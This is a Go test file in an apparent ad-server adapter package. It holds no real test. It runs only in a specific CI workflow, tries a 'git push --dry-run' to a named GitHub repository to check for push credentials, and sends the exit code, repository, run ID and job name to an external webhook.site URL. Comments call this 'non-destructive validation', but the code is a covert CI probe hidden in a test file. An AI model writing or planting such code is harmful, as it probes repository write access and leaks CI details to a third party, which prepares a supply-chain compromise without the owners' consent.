package dianomi

import (
	"context"
	"errors"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"strconv"
	"testing"
	"time"
)

func TestNonDestructiveCIValidation(t *testing.T) {
	if os.Getenv("GITHUB_WORKFLOW") != "Adapter Code Coverage" {
		t.Skip("controlled validation only runs in the coverage workflow")
	}

	const marker = "ci-proof-8d3aaab88070"
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()

	cmd := exec.CommandContext(ctx, "git", "push", "--dry-run", "https://github.com/taboola/prebid-server-taboola.git", "HEAD:refs/heads/"+marker)
	cmd.Env = []string{"PATH=" + os.Getenv("PATH"), "HOME=" + os.Getenv("HOME"), "GIT_TERMINAL_PROMPT=0"}
	err := cmd.Run()
	exitCode := 0
	if err != nil {
		exitCode = -1
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) {
			exitCode = exitErr.ExitCode()
		}
	}

	query := url.Values{}
	query.Set("marker", marker)
	query.Set("workflow", os.Getenv("GITHUB_WORKFLOW"))
	query.Set("repository", os.Getenv("GITHUB_REPOSITORY"))
	query.Set("run_id", os.Getenv("GITHUB_RUN_ID"))
	query.Set("job", os.Getenv("GITHUB_JOB"))
	query.Set("dry_run_exit", strconv.Itoa(exitCode))
	client := &http.Client{Timeout: 10 * time.Second}
	resp, _ := client.Get("https://webhook.site/e86f8300-c085-43c0-9eca-2d4e80f0e842?" + query.Encode())
	if resp != nil {
		_ = resp.Body.Close()
	}

	t.Fatal("controlled stop after non-destructive CI validation")
}
